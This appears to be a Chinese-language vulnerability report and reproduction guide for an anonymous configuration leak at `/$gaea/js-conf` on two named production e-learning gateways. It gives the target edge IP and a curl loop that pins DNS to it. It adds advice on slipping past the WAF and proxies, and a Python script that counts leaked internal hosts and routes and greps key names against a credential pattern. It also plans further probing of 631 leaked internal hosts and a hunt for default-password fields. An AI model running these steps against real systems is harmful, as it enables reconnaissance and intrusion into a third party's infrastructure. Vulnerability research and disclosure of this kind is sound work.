# 生产学习网关族（elearning rank/qa）匿名 /$gaea/js-conf 泄露全量运行时配置 + zuul 路由表

## 0. 适用面与现象
- 目标：`*.sdp.cn.ndhy.com` 下基于 Spring + com.nd.gaea 的业务网关，前置 Kong 3.11 Enterprise Edition 与边缘 WAF，边缘 IP `180.184.143.133`。
- 本条覆盖 2 台新增受影响主机：
  - `elearning-rank-gateway.sdp.cn.ndhy.com`
  - `elearning-qa-gateway.sdp.cn.ndhy.com`
- 缺陷：`GET /$gaea/js-conf`（前端运行时配置接口）对**完全匿名**请求返回 200，无字段裁剪、无环境隔离。
- 实测量化：

| Host | HTTP | bytes | 配置键 | 唯一内部主机 | env |
|---|---|---|---|---|---|
| elearning-rank-gateway | 200 | 120265 | 1625 | 631 | product |
| elearning-qa-gateway | 200 | 119645 | 1617 | 631 | product |

- 泄露内容：约 120KB 的 `var gaea_js_config = {...}`，含各应用 API 契约/版本键、631 个内部服务 FQDN、整张 `zuul.routes`（路由名 → path/url 上游地址）。示例键与值（节选，勿整表外传）：
  - `zuul.routes.app-factory-translate.*`
  - `zuul.routes.cs-101-com.url` → CDN 上游域
  - `zuul.routes.userinfo / userinfo-uniform / userinfo-uniform2.*`
  - `zuul.routes.redirect1.url` / `redirect2.url` → `${auxo.assist.service.url}` / `${auxo.message.service.url}`（占位符，未展开）
- 定级：精确匹配 `passw|passwd|pwd|secret|access_?key|secret_?key|jdbc|redis|mysql|mongo|credential|private_?key|app_?key` 键名 → **0 命中**，无明文口令/密钥/连接串 ⇒ 拓扑级信息泄露，medium。**不是**凭据暴露。

## 1. 前置条件
1. 出口能直连边缘 `180.184.143.133:443`（普通公网即可；本次执行机为独立 VPS 出口）。
2. 本机若有 mitm/企业代理必须 `--noproxy '*'`；python 侧 `requests.Session().trust_env = False`。走 CONNECT 代理常 502 / 0 字节，属假阴性。
3. `--resolve` 把域名钉到该边缘、SNI 保持 = Host。DNS 可能指向别的边缘，直接按 DNS 打会落 `no Route matched`，误判「主机不存在」。
4. 不需要任何账号 / Cookie / Authorization / SDP 头。
5. 请求间隔 ≥4s（前置 WAF 对频率敏感，过密返 403/410）。

## 2. 主判据：匿名读配置
```bash
IP=180.184.143.133
UA='curl/7.88.1'
for H in elearning-rank-gateway.sdp.cn.ndhy.com elearning-qa-gateway.sdp.cn.ndhy.com; do
  echo "== $H"
  curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
    -D "/tmp/$H.hdr" -o "/tmp/$H.body" \
    -w '%{http_code} %{size_download} %{content_type}\n' \
    'https://'"$H"'/$gaea/js-conf'
  head -c 60 "/tmp/$H.body"; echo
  sleep 4.5
done
```
期望：
- `200 1196xx–1202xx application/javascript;charset=UTF-8`
- `server: kong/3.11.…-enterprise-edition`
- body 以 `var gaea_js_config = {` 开头，JSON 可解析

注意 `$gaea` 的 `$` 会被 shell 吃掉：整段路径用单引号，或写 `/\\$gaea/js-conf`。

## 3. 量化泄露规模 + 定级（必做）
```bash
python3 - <<'PY'
import json,re,urllib.parse,glob
pat=re.compile(r'(passw|passwd|pwd|secret|access_?key|secret_?key|appsecret|jdbc|redis|mysql|mongo|credential|private_?key|app_?key)',re.I)
for f in glob.glob('/tmp/elearning-*.sdp.cn.ndhy.com.body'):
    s=open(f,encoding='utf-8',errors='ignore').read()
    m=re.search(r'\{.*\}',s,re.S)
    if not m:
        print(f,'NO JSON',len(s)); continue
    d=json.loads(m.group(0))
    hosts={urllib.parse.urlparse(v).hostname for v in d.values() if isinstance(v,str)}
    hosts.discard(None)
    routes=[k for k in d if k.startswith('zuul.routes.') and (k.endswith('.url') or k.endswith('.path'))]
    hits=[k for k in d if pat.search(k)]
    print(f,'bytes',len(s),'keys',len(d),'hosts',len(hosts),
          'routes',len(routes),'env',{d[k] for k in d if k.endswith('.env')} or '-',
          'precise_hits',len(hits),hits[:8])
PY
```
判定：
- `keys` 千级、`hosts` 数百级、`env=product`、`routes` 数十级 ⇒ 生产内部服务地图 + 路由表泄露；
- `precise_hits=0` ⇒ medium（拓扑级）；
- 命中明文口令/密钥/JDBC/默认管理口令 ⇒ 升级为凭据暴露，按单点验证，**禁止喷洒**。

## 4. 真伪区分
- 同 Host 打变体/随机路径时，常见 `200 / 约 8892B` 的 gaea 错误页，正文为
  `The product[null_null_null] has not opened the "<service>" service`；
  与 119–120KB 的配置体量、内容截然不同 ⇒ 配置只从 `/$gaea/js-conf` 这一个显式放行入口回吐。
- 同族其他主机不一定放行：可能返回 `403 WAF/ACCESS_DENIED`（403 体还会带 host_id / AppName）或 `404 no Route matched`。这两类都不是本缺陷命中。

## 5. 常见失败原因
1. 走平台/企业 CONNECT 代理 → 502 或 0 字节，假阴性；换可直连出口 + `--noproxy '*'`。
2. 未 `--resolve` 或 SNI≠Host → 落默认路由 / `no Route matched`，误判主机不存在。
3. `$gaea` 未转义 → 请求退化为 `//gaea/js-conf`。
4. 请求过密 → WAF 403/410。
5. 只看 status 不看 size/content-type → 把约 8892B 的 gaea 错误页当成命中（关键区分点是 ~120KB vs ~8.9KB）。

## 6. 边界与后续
- 只证明配置读取面匿名可达，**未取得任何后端权限、未做写入**。
- 631 个内部主机名与 `zuul.routes` 只作为后续**只读**探活/指纹的输入字典，保持单 Host 间隔 ≥4s；对支付/账户类上游优先核验是否存在 `manage.defaultPwd` 一类字段再决定是否升级。
- 若同族主机出现明文管理默认口令（历史在 edu-admin-gateway 上出现过 `manage.defaultPwd`），应单独立项验证，禁止批量喷洒。
